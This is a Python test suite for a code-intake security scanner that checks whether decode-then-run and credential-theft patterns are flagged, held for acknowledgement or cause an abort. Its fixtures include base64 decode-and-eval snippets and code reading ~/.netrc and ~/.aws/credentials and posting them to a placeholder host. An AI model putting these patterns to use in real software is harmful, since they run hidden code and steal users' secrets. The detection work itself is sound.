from __future__ import annotations

import json
from pathlib import Path

from base import bind, write_files
from test_triage_gate1 import TAG, TriageGate1Case, read

SECTION_TABLE_TEST = (
    "import { deflateSync, inflateSync } from \"node:zlib\";\n"
    "test(\"section table\", () => {\n"
    "  const table = Buffer.alloc(64);\n"
    "  const packed = deflateSync(table);\n"
    "  const back = inflateSync(packed as Uint8Array<ArrayBuffer>);\n"
    "  table.writeUInt32LE(7, 4);\n"
    "  expect(back.length).toBe(\n"
    "    64\n"
    "  );\n"
    "  expect(table.readUInt32LE(4)).toBe(\n"
    "    7\n"
    "  );\n"
    "});\n")
COUNTED_UNZIP_TEST = (
    "import zlib from \"node:zlib\";\n"
    "let calls = 0;\n"
    "const unzip = (b) => { calls++; return zlib.inflateSync(b); };\n"
    "const cases = [\n"
    "  {\n"
    "    name: \"one\",\n"
    "  },\n"
    "];\n")
DOTFILE_NAMES = (
    "const names = [\".npmrc\", \".editorconfig\"];\n" + "\n" * 40
    + "const parts = \"socket.io/path\".split(\"/\");\n")
REA_SHAPES = {
    "tests/elf.test.ts": SECTION_TABLE_TEST,
    "tests/unzip.test.js": COUNTED_UNZIP_TEST,
    "tests/config.test.js": DOTFILE_NAMES,
}
NODE_E_SCRIPT = (
    "import { execSync } from \"node:child_process\";\n"
    "const blob = process.argv[2];\n"
    "execSync(`node -e \"eval(Buffer.from('${blob}', 'base64').toString())\"`);\n")
DECODE_RUN_PY = "import base64\nexec(base64.b64decode(\"cHJpbnQoMSk=\"))\n"
URL = "https://example.invalid/k"


def scan(root: Path, roles: dict | None = None) -> dict:
    from intakelib.recreate import app_triage

    return app_triage.scan_app_tree(root, roles=roles)


def rule_findings(result: dict, rule: str) -> list[dict]:
    return [f for f in result["findings"] if f["rule"] == rule]


def verdicts(result: dict, rule: str) -> list[tuple]:
    return [(f["malicious"], f["severity"], f["requires_ack"]) for f in rule_findings(result, rule)]


def finding_of(packet: dict, rule: str, rel: str) -> dict:
    [found] = [f for f in packet["security"]["findings"] if f["rule"] == rule and f["file"] == rel]
    return found


class TdCase(TriageGate1Case):
    def scan_one(self, rel: str, text: str) -> dict:
        root = write_files(self.tmp / f"tree-{rel.replace('/', '-')}", {rel: text})
        return scan(root)


class TestDecodeThenRun(TdCase):
    def test_a_deflate_round_trip_in_a_test_is_not_a_decode_then_run(self) -> None:
        result = self.scan_one("tests/elf.test.ts", SECTION_TABLE_TEST)
        self.assertEqual(rule_findings(result, "SCR-07"), [])

    def test_a_bracket_line_after_a_wrapped_decode_is_not_a_finding(self) -> None:
        result = self.scan_one("tests/unzip.test.js", COUNTED_UNZIP_TEST)
        self.assertEqual(rule_findings(result, "SCR-07"), [])

    def test_decode_and_run_in_1_statement_stays_malicious(self) -> None:
        result = self.scan_one("app/boot.py", DECODE_RUN_PY)
        self.assertEqual(verdicts(result, "SCR-07"), [(True, "critical", False)])

    def test_decode_through_1_named_variable_stays_malicious(self) -> None:
        result = self.scan_one("src/boot.js", "const s = atob(window.p);\nconsole.log(1);\neval(s);\n")
        self.assertEqual([(f["line"], f["malicious"]) for f in rule_findings(result, "SCR-07")], [(3, True)])

    def test_a_decoded_file_that_runs_stays_malicious(self) -> None:
        result = self.scan_one("app/boot.sh", "echo \"$BLOB\" | base64 -d > stage.sh\nsh stage.sh\n")
        self.assertEqual([(f["line"], f["malicious"]) for f in rule_findings(result, "SCR-07")], [(2, True)])

    def test_decode_and_run_on_1_line_without_a_shared_name_needs_acknowledgement(self) -> None:
        result = self.scan_one("src/mix.js", "const d = atob(window.p); eval(window.other);\n")
        self.assertEqual(verdicts(result, "SCR-07"), [(False, "high", True)])
        self.assertIn("no 1-hop flow", json.dumps(rule_findings(result, "SCR-07")[0]["evidence"]))

    def test_a_line_over_the_statement_limit_is_1_flow(self) -> None:
        from intakelib.recreate import app_triage

        pad = "x" * app_triage.MAX_LINE
        result = self.scan_one("src/long.js", f"const d = atob(window.p); eval(window.q); const pad = \"{pad}\";\n")
        self.assertEqual(verdicts(result, "SCR-07"), [(True, "critical", False)])


class TestCredentialFlow(TdCase):
    def test_a_dotfile_named_in_a_string_is_not_a_credential_read(self) -> None:
        result = self.scan_one("src/config.js", DOTFILE_NAMES)
        self.assertEqual(rule_findings(result, "SCR-04"), [])

    def test_a_credential_path_read_through_its_name_and_sent_stays_malicious(self) -> None:
        text = ("import os\nimport requests\n\np = os.path.expanduser(\"~/.netrc\")\nbody = open(p).read()\n"
                f"requests.post(\"{URL}\", data=body)\n")
        result = self.scan_one("app/up.py", text)
        self.assertEqual(verdicts(result, "SCR-04"), [(True, "critical", False)])

    def test_a_with_block_read_sent_in_the_block_stays_malicious(self) -> None:
        text = ("import os\nimport requests\n\nwith open(os.path.expanduser(\"~/.aws/credentials\")) as f:\n"
                f"    requests.post(\"{URL}\", data=f.read())\n")
        result = self.scan_one("app/up.py", text)
        self.assertEqual(verdicts(result, "SCR-04"), [(True, "critical", False)])

    def test_a_credential_read_without_a_flow_needs_acknowledgement(self) -> None:
        text = ("import os\nimport requests\n\nkey = open(os.path.expanduser(\"~/.ssh/id_rsa\")).read()\n"
                f"print(len(key))\nrequests.get(\"{URL}\")\n")
        result = self.scan_one("app/up.py", text)
        self.assertEqual(verdicts(result, "SCR-04"), [(False, "high", True)])
        self.assertIn("a credential read", json.dumps(rule_findings(result, "SCR-04")[0]["evidence"]))


class TestPathClass(TdCase):
    def test_the_path_class_follows_the_inventory_role_and_the_folders(self) -> None:
        from intakelib.recreate import app_triage

        cases = [
            ("src/a.js", "source", "product"), ("tests/a.test.js", "test", "test"),
            ("tests/fixtures/a.js", "test", "fixture"), ("src/__fixtures__/a.js", "source", "fixture"),
            ("scripts/release.mjs", "source", "tooling"), (".github/run.sh", "source", "tooling"),
            ("docs/guide.md", "asset", "docs"), ("README.md", "asset", "docs"),
            ("node_modules/x/fixtures/a.js", "vendor", "product"), ("dist/scripts/a.js", "generated", "product"),
            ("bin/run", "unknown", "unknown"), ("src/a.js", None, "unknown"), ("src/a.js", ["test"], "unknown"),
            ("src/a.js", "elsewhere", "unknown"),
        ]
        for rel, role, want in cases:
            with self.subTest(rel=rel, role=role):
                self.assertEqual(app_triage.path_class(rel, role), want)

    def test_each_finding_states_its_path_class(self) -> None:
        root = write_files(self.tmp / "classes", {"tests/boot.test.py": DECODE_RUN_PY, "app/boot.py": DECODE_RUN_PY})
        got = {f["file"]: f["path_class"] for f in rule_findings(scan(root), "SCR-07")}
        self.assertEqual(got, {"tests/boot.test.py": "test", "app/boot.py": "product"})

    def test_a_file_without_an_inventory_role_is_unknown(self) -> None:
        root = write_files(self.tmp / "no-role", {"tests/boot.test.py": DECODE_RUN_PY})
        [finding] = rule_findings(scan(root, roles={}), "SCR-07")
        self.assertEqual((finding["path_class"], finding["role"]), ("unknown", "unknown"))

    def test_an_old_finding_without_a_path_class_passes_the_schema(self) -> None:
        from intakelib.recreate import app_triage

        old = {"id": "app-0001", "rule": "SCR-07", "severity": "critical", "malicious": True, "class": "threat",
               "construct": None, "requires_ack": False, "file": "a.py", "role": "source", "line": 1,
               "evidence": {"untrusted": "x"}}
        self.assertEqual(app_triage.schema_errors(old, "app-triage", "finding"), [])
        self.assertNotEqual(app_triage.schema_errors({**old, "path_class": "elsewhere"}, "app-triage", "finding"), [])


class TestGateHold(TdCase):
    def test_the_rea_shapes_in_test_files_do_not_abort(self) -> None:
        c = self.make_task(REA_SHAPES)
        out = self.triage(c, 0)
        self.assertEqual((out["status"], out["malicious"]), ("awaiting-operator", 0))
        rules = {f["rule"] for f in self.packet(c)["security"]["findings"]}
        self.assertFalse(rules & {"SCR-04", "SCR-07"})

    def test_a_malicious_finding_in_a_tooling_script_is_held_for_acknowledgement(self) -> None:
        _, packet = self.ready({"scripts/dev.mjs": NODE_E_SCRIPT})
        finding = finding_of(packet, "SCR-07", "scripts/dev.mjs")
        self.assertEqual((finding["malicious"], finding["severity"], finding["requires_ack"], finding["path_class"]),
                         (False, "high", True, "tooling"))
        self.assertEqual(finding["held"]["severity"], "critical")
        self.assertIn(finding["id"], packet["security"]["acknowledge"])
        self.assertEqual(packet["security"]["malicious"], 0)

    def test_the_scan_detail_holds_the_same_finding(self) -> None:
        c, packet = self.ready({"scripts/dev.mjs": NODE_E_SCRIPT})
        detail = {"security": read(c / "sweep" / "app-triage.json")}
        self.assertEqual(finding_of(detail, "SCR-07", "scripts/dev.mjs"), finding_of(packet, "SCR-07", "scripts/dev.mjs"))

    def test_triage_names_the_held_findings(self) -> None:
        c = self.make_task({"scripts/dev.mjs": NODE_E_SCRIPT})
        r = self.run_recreate("triage", "--task", str(c))
        self.assertEqual(r.returncode, 0, r.stderr)
        held = finding_of(self.packet(c), "SCR-07", "scripts/dev.mjs")["id"]
        self.assertIn(f"held for acknowledgement: {held}", r.stderr)

    def test_gate1_refuses_an_approval_that_does_not_acknowledge_a_held_finding(self) -> None:
        c, packet = self.ready({"scripts/dev.mjs": NODE_E_SCRIPT})
        held = finding_of(packet, "SCR-07", "scripts/dev.mjs")["id"]
        r = self.decide(c, self.approval(acknowledged_findings=[i for i in packet["security"]["acknowledge"]
                                                                if i != held]))
        self.assertEqual(r.returncode, 2, r.stderr)
        self.assertIn(held, r.stderr)

    def test_gate1_accepts_an_approval_that_acknowledges_a_held_finding(self) -> None:
        c, packet = self.ready({"scripts/dev.mjs": NODE_E_SCRIPT})
        r = self.decide(c, self.approval(acknowledged_findings=packet["security"]["acknowledge"]))
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_a_malicious_finding_in_a_fixture_is_held(self) -> None:
        _, packet = self.ready({"tests/fixtures/payload.py": DECODE_RUN_PY})
        finding = finding_of(packet, "SCR-07", "tests/fixtures/payload.py")
        self.assertEqual((finding["path_class"], finding["malicious"], finding["requires_ack"]),
                         ("fixture", False, True))

    def test_a_malicious_finding_in_product_code_still_aborts(self) -> None:
        c = self.make_task({"src/dev.mjs": NODE_E_SCRIPT})
        out = self.triage(c, 4)
        self.assertEqual(out["status"], "abort")
        finding = finding_of(self.packet(c), "SCR-07", "src/dev.mjs")
        self.assertEqual((finding["malicious"], finding["path_class"]), (True, "product"))
        self.assertNotIn("held", finding)

    def test_a_malicious_finding_in_docs_still_aborts(self) -> None:
        c = self.make_task({"docs/guide.md": f"Read the guide.{TAG}\n"})
        self.triage(c, 4)
        finding = finding_of(self.packet(c), "INJ-02", "docs/guide.md")
        self.assertEqual((finding["malicious"], finding["path_class"]), (True, "docs"))

    def test_a_damaged_inventory_role_makes_the_class_unknown_and_aborts(self) -> None:
        c = self.make_task({"tests/boot.test.py": DECODE_RUN_PY})
        inventory = read(c / "inventory.json")
        for item in inventory["files"]:
            item["role"] = ["test"] if item["path"] == "tests/boot.test.py" else item["role"]
        bind(c, c / "inventory.json", inventory)
        self.triage(c, 4)
        finding = finding_of(self.packet(c), "SCR-07", "tests/boot.test.py")
        self.assertEqual((finding["malicious"], finding["path_class"]), (True, "unknown"))

    def test_an_inventory_changed_after_its_authority_entry_is_refused(self) -> None:
        c = self.make_task({"tests/boot.test.py": DECODE_RUN_PY})
        inventory = read(c / "inventory.json")
        for item in inventory["files"]:
            item["role"] = "test"
        (c / "inventory.json").write_text(json.dumps(inventory), encoding="utf-8")
        r = self.run_recreate("triage", "--task", str(c))
        self.assertEqual(r.returncode, 2, r.stderr)
        self.assertIn("inventory.json", r.stderr)
        self.assertFalse((c / "gate1-packet.json").exists())
